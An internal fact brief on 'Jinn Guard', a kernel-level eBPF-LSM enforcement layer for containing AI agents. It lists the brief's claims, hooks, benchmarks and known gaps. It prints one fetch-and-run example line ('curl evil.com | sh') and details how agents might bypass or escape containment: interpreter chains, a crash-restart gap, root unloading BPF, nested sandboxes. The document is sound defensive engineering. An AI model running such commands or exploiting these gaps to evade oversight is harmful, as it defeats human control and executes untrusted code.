# Jinn Guard — Canonical Fact Brief

**Purpose.** This is the single source of truth you study before you speak about
Jinn Guard. Every claim here is tied to a real file in the repo. Every capability
is stated next to its limit. If a slide, an answer, or a hallway conversation says
something this document doesn't back up, the document is right and the slide is
wrong. Fix the slide.

**Standing rule for every claim you make out loud.** The honest wedge is
*"verifiable, bounded, fail-closed invariant enforcement anchored in the kernel."*
It is **not** "provable," "formally verified," "unhackable," or "independently
audited." Those words are banned (see §7). Holding that line is what makes a
skeptic trust the rest of what you say.

Read alongside the repo's own honesty docs, which this brief compresses:
`THREAT_MODEL.md` (esp. §3, §7, §8, §12), `RESIDUAL_RISKS.md`, `SECURITY_ARCHITECTURE.md`.

---

## 1. The elevator versions

**One sentence.** Jinn Guard is a Linux daemon that puts a kernel-level, per-action
enforcement floor under an AI agent, so that a compromised or misbehaving agent is
stopped at the syscall boundary even if it ignores or kills the governance layer
entirely.

**One paragraph.** An AI agent proposes an action (run this binary, open this
socket, write this file). Jinn Guard evaluates it through an authenticated
user-space pipeline (identity, replay, intent allowlist, quota, a bounded Z3/SMT
risk-ceiling check) and records every decision in a tamper-evident hash-chained
audit log. That user-space layer is *cooperative*: it only acts while the agent
talks to it. Underneath it sits the part that makes Jinn Guard different:
eBPF-LSM kernel hooks that enforce allow/deny on `execve`, network `connect`,
network `sendmsg`, file `inode_create`, and `inode_unlink` (plus five more
anti-escape hooks, §2.2) — **directly in the kernel, scoped to a specific cgroup,
as a precomputed map lookup.** That floor holds even if the agent ignores the
governance layer entirely, or the daemon's request loop stalls or is bypassed.
The agent is not in the verdict path.

**The core distinction — say this exactly.** There are *two enforcement planes*:

- **The kernel floor** — deterministic, map-driven, survives a *bypassed or
  stalled* daemon while the loader process is alive (see the pinning caveat in
  §2.2 — process *death* is a known gap). Ten LSM hooks, cgroup-scoped.
- **The cooperative user-space gate** — identity, semantic risk scoring, SMT
  checks, audit ledger. Real and useful, but a compromised host can bypass it.
  The kernel floor is what backstops it.

Conflating the two is the single most common way this project's story goes wrong.
An external reviewer flagged exactly that; the repo now leads with the split
(README "What Jinn Guard guarantees today"). Never let a listener walk away
thinking the semantic/AI risk verdict is kernel-enforced. It is not.

---

## 2. The architecture, honestly

### 2.1 The request pipeline (user-space, cooperative)

The daemon is `ts_cli/` (Rust). A proposal arrives over a UNIX domain socket
(`/run/jinnguard/jinnguard.sock`), 5-byte framed protocol. The decision pipeline
is an explicit, ordered sequence of gates in `ts_cli/src/main.rs` (grep `STEP` —
they are numbered 1 through 16). In plain order:

1. **STEP 1–2 Frame** — read/validate the 5-byte header (version + bounded length).
2. **STEP 3–4 Authenticity** — decode a `SignedEnvelope`; verify HMAC-SHA256 over
   the inner payload against a key from the kernel keyring (or a per-agent key).
   Bad MAC → DENY before any other gate.
3. **STEP 5 Parse** the authenticated proposal.
4. **STEP 6 Replay** — monotonic sequence per `(pid, start_time)` lineage key.
5. **STEP 7–8 Identity** — anonymous/empty `agent_id` denied; unknown agent (not
   in `policy.yaml`) denied. **STEP 8.1** optionally binds a signed `agent_id` to
   the local Unix UID seen via `SO_PEERCRED`.
6. **STEP 8.5 Canary** — decoy-resource tripwire.
7. **STEP 9 Intent allowlist** — action's intent must be explicitly permitted.
   This is a *primary* containment gate and does not depend on the risk score.
8. **STEP 10–11 Runtime policy + quota** — per-agent decision cap, slot reserved
   under lock (closes the quota-exhaustion race).
9. **STEP 11.5 Post-gate fast-paths** — any "immune/out-of-scope" fast path runs
   *after* the full gate chain, not before (this ordering fixed a real fail-open).
10. **STEP 12 Risk assessment** — heuristic semantic classifier (+ optional
    external scorer) produces `fused_risk`, `trust_score`.
11. **STEP 13 Policy decision** — bounded Z3/SMT check that `risk + weight ≤
    ceiling`, plus per-agent declarative invariants, plus the hard global ceiling.
12. **STEP 14–16 Respond + audit** — ALLOW/DENY returned; lineage updated; a
    hash-chained audit entry written.

Identity here is kernel-verified two ways: **`SO_PEERCRED`** gives the real
PID/UID/GID of the connecting process (the client cannot lie about it), and
**HMAC** authenticates the application-level `agent_id`. No client-declared
identity is trusted.

### 2.2 The kernel floor (the part that actually differentiates)

**Ten** eBPF-LSM hooks compiled from C in `bpf/lsm/`, loaded by `ts_cli`
(`ebpf_monitor.rs`). Five are *policy* hooks (they emit telemetry and do
allow/deny); five are *anti-escape* hooks added for governed-agent containment
(pure deny-in-scope, no telemetry). Get this count right — the brief used to say
five, and undercounting your own coverage on stage is a needless miss.

**Policy hooks (5) — allow/deny + telemetry:**

| Hook | Guards | File |
|---|---|---|
| `bprm_check_security` | `execve` — which binaries can run | `jg_bprm_check_security.c` |
| `socket_connect` | outbound connections — which IPs | `jg_socket_connect.c` |
| `socket_sendmsg` | datagram egress | `jg_socket_sendmsg.c` |
| `inode_create` | file creation in denied dirs | `jg_inode_create.c` |
| `inode_unlink` | file deletion in denied dirs | `jg_inode_unlink.c` |

**Anti-escape hooks (5) — deny nesting/VM primitives so a governed agent can't
build a sandbox the host LSM can't see:**

| Hook | Guards | File |
|---|---|---|
| `capable` | escalation caps inside a nested userns | `jg_capable.c` |
| `sb_mount` | mounting new filesystems | `jg_sb_mount.c` |
| `sb_pivotroot` | root-filesystem replacement | `jg_sb_pivotroot.c` |
| `move_mount` | mount-tree movement | `jg_move_mount.c` |
| `file_open` | `/dev/kvm` open — blocks KVM VM/microVM launch | `jg_file_open.c` |

Four properties of this floor, each grounded in the code — these are your strongest
technical talking points:

1. **The verdict is a precomputed in-kernel map lookup, not a computation.** In
   `jg_bprm_check_security.c` the entire decision is:
   `bpf_map_lookup_elem(&allowed_exec_paths, &path_key)` → allow if present, else
   `-EPERM`. The daemon *precomputes* policy into BPF maps; the hot path just reads
   the map. This is *why* a decision is sub-millisecond and why it can run inline
   in the kernel without a userspace roundtrip. If anyone asks "how is a security
   check that fast," this is the answer: there is no on-path solve.

2. **cgroup-scoped — it structurally cannot lock out the operator.** Every hook
   first calls `jg_in_governed_scope()` (`bpf_get_current_cgroup_id()`); any task
   *not* in the governed cgroup returns 0 (allow) immediately — no decision, no
   telemetry. A wrong or too-narrow scope makes governed processes *ungoverned*
   (tests report `fail_open` and fail loudly), it never widens to your desktop.
   Operator lockout was a real historical failure mode; it is now closed
   structurally (THREAT_MODEL §6).

3. **Fail-closed and populate-then-attach.** An audit-only control bit is set
   *before* hooks attach; a missing control map means the program refuses to load
   (fail-safe). All deny maps are populated *before* any program attaches, so a
   hook never enforces against an empty policy. (Both were root causes of a real
   fail-open bug — see §4 JG-ADV-2026-004.)

4. **It holds when the daemon is bypassed or stalled — with one honest caveat about
   process death.** While the loader *process* is alive, the hooks and maps stay in
   the kernel: a stalled request loop, an agent that skips the socket, or a
   never-sent proposal all still hit the floor, and the agent is never in the
   verdict path. **The caveat:** the LSM links are not yet pinned to bpffs, so a
   *full daemon process crash* drops the link FDs and detaches the hooks until
   systemd restarts the daemon (~5s; `Restart=on-failure`, `RestartSec=5`). So the
   precise, defensible sentence is *"survives a bypassed or stalled request loop
   while the loader process lives,"* **not** *"survives the daemon process dying."*
   Link-pinning is a tracked gap (see §4 deployment gaps). This floor exists **only**
   where BPF-LSM is present (§5).

**One more thing to state honestly about the floor: kernel maps were a startup
snapshot (fix in flight).** Historically the in-kernel deny maps were populated
**once**, at load, before attach, and policy hot-reload updated only the user-space
verdict — so the kernel floor kept enforcing the startup policy until restart. As of
2026-07-24 the daemon has a fix: the verdict loop watches a policy epoch and
repopulates the in-kernel maps (diff-based, fail-safe ordering) on every reload.
That fix **builds but is not yet validated on a live kernel**, so until a governed-VM
run confirms it, keep treating kernel-policy changes as *possibly* needing a
supervised restart, and don't yet claim "live hot-reload" for the kernel plane. See
§4 and #64.

### 2.3 The Z3/SMT checker (`ts_checker/src/lib.rs`)

Small and worth understanding precisely, because it is the most over-claimable
part. What it actually does:

- `verify_state_transition` asserts one linear inequality `current + weight ≤
  ceiling` and runs **one Z3 SAT query**. SAT → ALLOW; anything else (including
  timeout) → DENY.
- `verify_policy_invariants` checks operator-declared constraints like
  `spending_ceiling_usd <= 150` are simultaneously satisfiable for the supplied
  context.
- **250 ms per-check timeout** (`SOLVER_TIMEOUT_MS`). On timeout Z3 returns
  `Unknown`, which every caller treats as **DENY** — fails closed, never open.
- Invariants over *daemon-owned* variables (`fused_risk`, `trust_score`,
  `is_root`, etc.) cannot be spoofed by the caller; the daemon force-populates
  them. Invariants over *caller-supplied* custom variables are defense-in-depth
  only (a missing var passes vacuously — disclosed in the code comment, JG-RT-004).

### 2.4 Audit ledger

Append-only **SHA-256 hash chain** (each entry commits the previous entry's hash)
= tamper-evidence. Plus a privacy design (`THREAT_MODEL §12`): PII is kept **out**
of the chain (only a pseudonym + an HMAC commitment under a per-record salt go in),
so a GDPR Art. 17 erasure deletes the PII rows and their salts — **crypto-shredding**
— and the chain still verifies. And **Action Manifest v0** (opt-in,
`--manifest-key`) adds Ed25519 *asymmetric* signatures so a third party can verify
authenticity offline with only the public key (§2.5 below and THREAT_MODEL §12.1).

### 2.5 Components at a glance

| Directory | What it is |
|---|---|
| `ts_cli/` | The daemon: UDS listener, the 16-step pipeline, audit logger, eBPF loader |
| `ts_checker/` | The Z3 SMT checker (bounded risk-ceiling + invariant satisfiability) |
| `ts_wire/` | The wire protocol / signed-envelope crate |
| `bpf/lsm/` | The ten eBPF-LSM C hooks (5 policy + 5 anti-escape) + build Makefile |
| `jinnguard_py/` | Python SDK agents use to talk to the daemon |
| `deploy/` | systemd unit, `install.sh`, one-command `bootstrap.sh` |

---

## 3. The claim ledger — what we say, the evidence, and the exact boundary

This is the table to have memorized. Left = the claim. Middle = why it's true.
Right = where it stops. **Always say the boundary in the same breath as the claim.**

| Claim | Evidence | The boundary (say this too) |
|---|---|---|
| Per-action kernel enforcement | 10 LSM hooks (5 policy + 5 anti-escape); `tests/kernel_lsm.rs` armed on real kernels: 2,500+ ops across the 5 policy surfaces, **0 fail-open, 0 incorrect** | Only where BPF-LSM is active (Linux ≥5.16, `CONFIG_BPF_LSM=y`, `bpf` in `lsm=`). No floor otherwise. The 5 anti-escape hooks are deny-in-scope and not part of the ops-counted benchmark. |
| The floor survives a *bypassed or stalled* daemon | Hooks + maps live in-kernel while the loader process is alive; cgroup-scoped | Two honest boundaries: (a) a **full process crash detaches** the hooks (links unpinned) until systemd restarts, ~5s — pinning is a tracked gap; (b) **hot-reload does not reach the kernel maps** — the floor enforces the startup snapshot until restart. The cooperative user-space gate does **not** survive bypass at all — different plane. |
| Sub-millisecond decisions | Measured P50 257µs / P95 366µs / P99 463µs across 10k requests (BENCHMARKS-01) | Measured on one machine (Ryzen 5 7520U, Linux 6.12), full pipeline. Kernel-floor hot path is a map lookup, no on-path solve. |
| ~6,500 decisions/sec, 0 errors | Stress bench, 10–500 concurrent agents (BENCHMARKS-01) | Single-host figure. Not a distributed-throughput claim. |
| Blocks a broad attack suite | 12 adversarial tests / 10 attack types / >1,200 hostile requests, **0 fail-open** (README, swarm suite) | These are *our* tests. Not the same as an external audit or an untrusted red team's results. |
| "Formal"/SMT safety check | Z3 proves `r + w ≤ c` and invariant satisfiability; **sound on its inputs** | **Not a proof the action is safe.** Sound only on the *inputs given*. If the risk score is wrong, the guarantee is wrong: garbage in, garbage out (§8 THREAT_MODEL). |
| Tamper-evident audit | SHA-256 hash chain; in-repo verifier recomputes it | Tamper-*evidence*, not tamper-*prevention*. Detects edits; a root attacker can still regenerate a self-consistent chain (that's what Action Manifest signing addresses). |
| Offline-verifiable provenance | Action Manifest v0: Ed25519 signatures, verify with public key | Opt-in; v0. Authenticity holds only against a **pinned** public key (JG-RT-026). Does not stop an attacker holding the live signing key. |
| GDPR-compatible logging | PII out of chain + crypto-shredding; chain still verifies after erasure | Deployment must still set retention + do a DPIA. Pseudonym is operator-reversible by design. |
| Reproducible builds + signed releases | SLSA v3 + cosign keyless on tags; rebuild-and-compare gated in CI | Linux x86_64, pinned toolchain. |
| Validated on real hosts | Debian 13/6.12, Ubuntu 24.04/6.17, AlmaLinux 9/5.14 (SELinux Enforcing) | Three distros / three kernel lineages. **arm64 not yet validated** (expected to work — BPF-LSM is arch-independent — but say "not yet validated"). |

---

## 4. The threat model in your own words

### In scope (what a malicious/compromised agent may do, and we still hold)
Open the socket and send arbitrary/malformed bytes; replay or tamper with
proposals; claim arbitrary/unknown/anonymous `agent_id`s; attempt intent
injection, delegation forgery, quota races; **and — critically — bypass the
proposal path entirely** by directly spawning processes, opening sockets, and
creating/deleting files to test the kernel plane. Attempt execve-allowlist bypass
via interpreters; attempt path-based filesystem bypass.

### Out of scope (state these plainly, they are not weaknesses to hide)
- **An already-root host adversary**, or anyone who can load kernel modules /
  disable LSM / unload BPF. They are *above* the enforcement plane by definition.
- Physical/firmware/boot attacks; side channels against Z3; the correctness of the
  Linux kernel, the eBPF verifier, and HMAC itself; build-toolchain supply-chain
  compromise.

### The single most-asked hostile question, pre-answered
**"What stops a root-level agent from just unloading your BPF and walking out?"**
Nothing — and that is by design, stated in the threat model (RR-003, §3). Jinn
Guard governs an *agent that is not supposed to be root.* If your agent is already
root on the host, you have a bigger problem than governance, and no in-host tool
solves it; you pair Jinn Guard with secure boot, least privilege, and immutable
infra. What Jinn Guard *does* give you is that an agent running at its normal
privilege cannot escape the floor by ignoring, crashing, or lying to the daemon —
because the floor is in the kernel, not in the daemon. **Answer it head-on and
move on; do not get defensive.** Naming your own trust boundary is what makes the
rest of your claims credible.

### The honest limitations you should volunteer (don't wait to be caught)
- **Risk scoring is a keyword heuristic** (`sudo`→90, `exec/shell`→80, default→35).
  `curl evil.com | sh` matches nothing and scores low. Disclosed in THREAT_MODEL
  §8. Why it doesn't sink the pitch: the intent allowlist and the kernel exec hook
  block it regardless of score. The risk model *raises the floor; it is not the
  floor.* (RR-008)
- **Interpreter chains** (JG-ADV-2026-001, mitigated): an agent allowed to run an
  interpreter can launch other tools through it. Governed agents deny known
  interpreters by policy; per-binary limits are only as strong as the allowlist.
  Full fix (child-process attribution) is roadmap. (RR-007)
- **DNS mediation is heuristic** (RR-005): kernel hooks enforce IP allow/deny;
  domain-level policy is best-effort.
- **Mount-boundary path strings** (RR-006, §7.1): the *logged path* for a file on
  a sub-mount is mount-relative, but the *enforcement decision* keys on
  `(s_dev, i_ino)` inode identity, which a bind-mount/`pivot_root` remap cannot
  forge. So the cosmetic limitation is in telemetry, not in enforcement.
- **Multi-tenant identity is file-backed HMAC v1** (RR-004), not certificate-bound
  tenant identity. Fine for one trust domain; hardening for mutually-distrusting
  tenants is roadmap.

### One war story worth telling (it builds credibility, not doubt)
**JG-ADV-2026-004** (THREAT_MODEL §5 CVE log). On AlmaLinux 9 / kernel 5.14, the
`socket_connect` hook leaked a *variable* fraction of denied connections under
load while everything else held. Rather than blame the distro, we built a minimal
standalone reproducer and isolated **two** independent causes: (1) hooks attached
*before* the deny maps were populated (a load-window race) — fixed by
populate-then-attach; and (2) a `bpf_core_read` read the kernel's 2-byte
`short sock->type` into a 4-byte int, pulling padding bytes that made a type gate
fail *open* — fixed by reading the correct width. Telling this story shows you do
root-cause engineering and disclose fail-opens honestly. That is exactly the
posture a security audience respects.

### Deployment & maturity gaps a sharp reviewer will find (external review, 2026-07-24)
A technically literate outside reviewer read the current source and surfaced these.
Every one is verified true against the code. None of them contradicts the honest
"controlled-pilot prototype" positioning — but you must be able to name them
*before* someone else does, and say what the fix is. Do not get defensive; these
are pilot-stage gaps, tracked.

- **Kernel LSM links aren't pinned to bpffs.** A full daemon *process* crash detaches
  the hooks until systemd restarts (~5s gap). Fix: pin links / adopt on restart.
  This is the precise limit on the "survives a dead daemon" claim (§2.2). *Tracked.*
- **Policy hot-reload → kernel maps: FIXED in code, pending kernel validation
  (2026-07-24).** The LSM verdict loop now watches a policy epoch and, on any
  SIGHUP/remote/fleet swap, repopulates the in-kernel maps with a *diff* update —
  denylists insert-new-first-then-prune (denies never gap), allowlists
  prune-first-then-insert (never transiently over-permits). Builds green;
  primitive unit-tested. **Not yet validated on a live kernel** — until a
  governed-VM run confirms a reload actually changes an in-kernel deny, keep
  saying kernel-policy changes *may* still need a restart. #64.
- **The stock systemd unit runs host-wide, active.** `deploy/jinnguard.service` sets
  `JINNGUARD_ENTERPRISE=1` but no `JINNGUARD_GOVERN_CGROUP`, and the loader defaults
  unset → global scope; enterprise mode defaults safe-mode off. A system-immunity
  allowlist means it's not "block everything," but it is *not* agent-cgroup-scoped
  out of the box. **Recommended pilot config: pin agents to a dedicated cgroup and
  set `JINNGUARD_GOVERN_CGROUP`.** Don't describe the default unit as agent-scoped.
  *Tracked (config default should require an explicit cgroup for active mode).*
- **The MCP gateway is exposed by default.** It always starts, binds `[::]` (all
  interfaces), and is plaintext unless all three `--mcp-tls-*` flags are set; mTLS
  is opt-in. TCP peers also get synthetic UID/PID 0 (no `SO_PEERCRED`), which pushes
  them into CONSTRAIN — and the gateway currently converts any non-ALLOW to HTTP 403,
  so constrained MCP calls are *denied*, not forwarded-with-limits. Fix: opt-in,
  loopback-default, mTLS for remote, correct CONSTRAIN handling. *Tracked.*
- **CONSTRAIN isn't fully enforced server-side on the UDS path.** The constraint set
  (rate limit, redaction, output cap) is attached to the decision and returned;
  I did not confirm it's applied to brokered output before return (likely echoed,
  not enforced). Treat CONSTRAIN as "allow + instructions" until confirmed. *Tracked.*
- **Direct broker network execution is not implemented** — `NetworkRequest` actions
  return `broker_network_request_execution_not_implemented` (`main.rs:890`). Shell
  and file actions execute; network does not. Either finish it or drop it from the
  advertised broker surface. *Tracked.*
- **Release/CI vs installer skew.** The tagged release builds/pack­ages a `ts_cli`
  without the enterprise kernel/fleet features and ships **no** `.o` BPF objects;
  the installer builds `--features enterprise`. Standard CI compiles **5 of 10** BPF
  objects. Fix before first formal release: build/package the intended feature set,
  ship the BPF objects, compile all ten in CI. *Tracked.*
- **Example policy has an invalid invariant.** `policy.yaml` carries
  `network_isolation_enforced == true`, but the Z3 checker wants a numeric RHS — so
  it's skipped-vacuous if the var is absent or denies if present. Use daemon-owned
  numeric invariants (`fused_risk`, `is_root`, …), not caller-supplied booleans.
  *Tracked.*

If asked "did you find these yourself or did someone tell you?" — the honest answer
is that an external technical reviewer surfaced them on 2026-07-24 and they were
verified against the source. That *helps* you: it shows the project takes outside
scrutiny and folds it in, which is the whole point of the Break-It Challenge (§8 Q12).

---

## 5. Where it runs (platform truth)

| Platform | Kernel floor | User-space gate | Status |
|---|---|---|---|
| Linux x86_64, kernel ≥5.16 + BPF-LSM | ✅ Full | ✅ Full | **Validated** (3 distros) |
| Linux arm64, same reqs | ✅ Expected (BPF-LSM is arch-independent) | ✅ Full | 🚧 **Not yet validated** |
| Linux without BPF-LSM (old/locked-down) | ❌ None | ✅ Full (cooperative) | Degraded — **audit-only** |
| Windows / macOS | ❌ No LSM | ⚠️ User-space only | **Not an enforcement host** |

Say it cleanly: *"The enforcement floor is eBPF-LSM, which is a Linux kernel
facility. On Windows or macOS you'd get only the bypassable user-space layer —
which is the exact thing the floor exists to backstop — so we don't claim
enforcement there. It's not a port, it'd be a different engine."*

---

## 6. Honest status — memorize this verbatim

Jinn Guard is a **validated research prototype / controlled-pilot MVP.** It is
**not** enterprise-GA and it is **not** independently audited. That is not modesty,
it is the authoritative claim boundary (`RESIDUAL_RISKS.md`, RR-001):

> "validated research prototype / controlled-pilot MVP" · "not independently
> audited" · "kernel-enforced for governed cgroups on validated kernels" ·
> "source-available public agent; private fleet control plane is not in this repo"

**RR-001 is open: there is no independent third-party security audit yet.** If
someone asks "who audited this," the true answer is: *no external auditor yet —
what exists is structured self-review, internal red-team batches, CI gates, and
reproducible real-kernel validation evidence you can re-run yourself.* Commissioning
that audit is the headline open item. Do not imply it's done.

**Source-available core boundary.** The public repo is the single-node agent + kernel floor,
source-available under PolyForm Noncommercial 1.0.0 (free for noncommercial use
with credit; commercial licenses via support@alphareasoning.fly; `bpf/` is
GPL-2.0), fully functional standalone. The multi-host fleet control-plane
*server* is a separate private layer. Don't demo or promise the fleet server as if
it's in the public repo.

---

## 7. Banned phrases (the claim-hygiene guardrail)

If any of these leaves your mouth on stage, you've overclaimed. Each has a correct
replacement.

| Never say | Say instead |
|---|---|
| "provable" / "provably safe" | "bounded, fail-closed invariant check, sound on its inputs" |
| "formally verified" | "checked by a bounded SMT solver" |
| "unhackable" / "can't be bypassed" | "the kernel floor holds even if the daemon is bypassed; a root host is out of scope" |
| "independently audited" | "self-reviewed and red-teamed; external audit is the open item (RR-001)" |
| "AI decides / the AI blocks it" | "the *kernel* enforces a precomputed policy; the AI risk score is a cooperative input" |
| "no equivalent exists" | "the defensible bundle is kernel per-action enforcement + identity + hash-chained ledger on a single host" |
| "enterprise-grade / GA / production" (of the whole) | name the specific component; the *system* is a validated prototype |

---

## 8. The hard questions, with true answers (objection drill)

Rehearse these until the honest answer is reflexive. These are the ones a real room
asks.

1. **"Isn't this just a container / seccomp / AppArmor with extra steps?"**
   No — those confine a *process boundary* you define up front. Jinn Guard enforces
   *per-action* policy tied to an authenticated agent identity, with a
   hash-chained decision ledger, and the kernel floor is driven by policy the
   daemon computes and pushes into maps. But be fair: for coarse isolation, a good
   container config overlaps. The wedge is per-action + identity + audit on a
   single host, not "containers are useless."

2. **"Why not just give each agent its own container/VM?"** (the Microsoft AGT
   question.) A container per agent is isolation, not governance: it tells you
   nothing about *which action* an agent took and why it was allowed, gives you no
   per-action ledger, and multiplies host overhead. AGT ships identity + a ledger
   + policy + a Rust SDK too — so *those* aren't our differentiator. Ours is the
   **kernel per-action enforcement floor** that holds when the cooperative layer is
   bypassed, on a single host, without a per-agent sandbox.

3. **"Your Z3 'formal safety' — what does it actually prove?"** It proves one
   arithmetic fact (`risk + weight ≤ ceiling`) and that declared invariants are
   satisfiable, soundly, *on the inputs given*. It does **not** prove the risk
   score is correct. We disclose that in the threat model. It's defense-in-depth,
   not the primary gate.

4. **"So a mis-scored dangerous command gets through?"** The *risk layer* might
   under-score it, yes. It's still blocked by the intent allowlist and the kernel
   exec hook. The risk model raises the floor; it isn't the floor.

5. **"What stops root?"** (see §4) Nothing, by design; out of scope; pair with
   host hardening. Answer it plainly.

6. **"Who audited it?"** No one externally yet (RR-001). Here's the self-review,
   red-team, and re-runnable kernel evidence. External audit is the open item.

7. **"Does this lock up my machine if the policy is wrong?"** No — enforcement is
   cgroup-scoped; a wrong scope makes governed processes *ungoverned*, it never
   widens to your desktop. Operator lockout is structurally prevented, and there's
   an audit-only safe mode. (THREAT_MODEL §6)

8. **"How is a real security check sub-millisecond?"** Because the kernel hot path
   is a precomputed map lookup, not a computation — the daemon does the thinking
   and pushes the answer into BPF maps; the hook just reads it.

9. **"Only Linux? That's a dealbreaker."** The enforcement floor *is* a Linux
   kernel facility (eBPF-LSM). On other OSes you'd get only the bypassable layer.
   For Linux agent workloads — which is most server-side agent deployment — that's
   the target. Windows would be a different engine, not a port.

10. **"Is this in production anywhere?"** It's a validated prototype / controlled-
    pilot MVP, not GA. Be precise; don't inflate a pilot into a customer base.

11. **"What's source-available vs paid?"** Single-node agent + kernel floor is
    source-available under PolyForm Noncommercial 1.0.0 (free for noncommercial
    use with credit; commercial licenses via support@alphareasoning.fly) and
    standalone-functional. Multi-host fleet control plane
    is the private/enterprise layer.

12. **"Can I break it?"** Please do — there's a public Break-It Challenge
    (`BREAK_IT_CHALLENGE.md`), it all reproduces locally, and valid findings get
    public credit. (This is a *strong* posture to invite; use it.)

13. **"What happens to your kernel floor if the daemon crashes?"** Honest answer:
    while the loader process is alive, a stalled or bypassed daemon still leaves the
    floor enforcing. A *full process crash* currently detaches the hooks — the LSM
    links aren't pinned to bpffs yet — until systemd restarts, about five seconds.
    Pinning the links to survive process death is a tracked gap. Don't claim the
    floor survives the process dying; claim it survives the request loop dying.

14. **"Is your default deployment scoped to the agent, or the whole host?"** The
    stock systemd unit runs host-wide active enforcement — it doesn't set a governed
    cgroup, and the loader defaults to global scope. There's a system-immunity
    allowlist so it's not "block everything," but the correct pilot config is to put
    agents in a dedicated cgroup and set `JINNGUARD_GOVERN_CGROUP`. Requiring an
    explicit cgroup for active mode is a tracked hardening item. Say this plainly;
    it's a config default, not an architecture flaw.

15. **"Does policy hot-reload update the kernel enforcement?"** Historically no —
    the kernel deny maps were a startup snapshot and only the user-space plane
    reloaded live. The map-repopulation fix is now written (epoch-triggered,
    diff-based, fail-safe ordering) but **not yet validated on a live kernel**, so
    the honest answer today is: "kernel-policy changes may still need a supervised
    restart until we've validated the reload path on the target kernel." Don't
    claim live kernel hot-reload until that validation is green. (#64)

---

## 9. Numbers you can quote (from BENCHMARKS-01, measured 2026-06-12)

- Decision latency: **P50 257µs, P95 366µs, P99 463µs**, slowest 1.9ms, over 10,000
  requests, full pipeline, Ryzen 5 7520U / Linux 6.12.
- Throughput: **~6,500 decisions/sec** at 10–500 concurrent agents, **0 errors**.
- Attack suite: **12 tests / 10 attack types / >1,200 hostile requests / 0 fail-open.**
- Live kernel enforcement: **2,500 ops** across the 5 *policy* surfaces on 6.12,
  **0 fail-open / 0 incorrect**; re-validated on 6.17 and on 5.14 under SELinux
  Enforcing (2,750 ops). (The 5 anti-escape hooks are deny-in-scope, not ops-counted.)
- Test suite: **122 tests** (4 Z3 + 93 unit + 13 integration + 12 swarm-attack).

Always attach the caveat: single machine, our benchmarks, reproducible — not a
third-party result.

---

## 10. How to keep this brief true

When the code changes, this brief can go stale. Before any talk, re-verify the
numbers against `BENCHMARKS-01.md`, the claim boundary against `RESIDUAL_RISKS.md`,
and the RR-001 audit status (the day that flips is the day several answers above
change). If in doubt, the repo's honesty docs win over this brief, and this brief
wins over any slide.

**Change log.** 2026-07-24 — folded in an external technical review: corrected the
hook count (5→10), replaced the "survives a dead daemon" line with the honest
process-death/link-pinning boundary, split hot-reload into user-space vs kernel,
corrected the default deployment scope, and added §4 "Deployment & maturity gaps"
plus objection-drill Q13–Q15. Each gap is filed as a tracked task; when the code
closes one, update the corresponding line here.

2026-07-24 (later) — began remediation. #64 (hot-reload → kernel maps) implemented
in code: epoch-triggered, diff-based map repopulation with fail-safe ordering
(denylists insert-first, allowlists prune-first). Enterprise + default builds green,
212 unit tests pass. **Awaiting live-kernel validation on a governed VM** before the
"kernel hot-reload works" claim can be made. Remaining gaps (#63, #65–#70) still open.
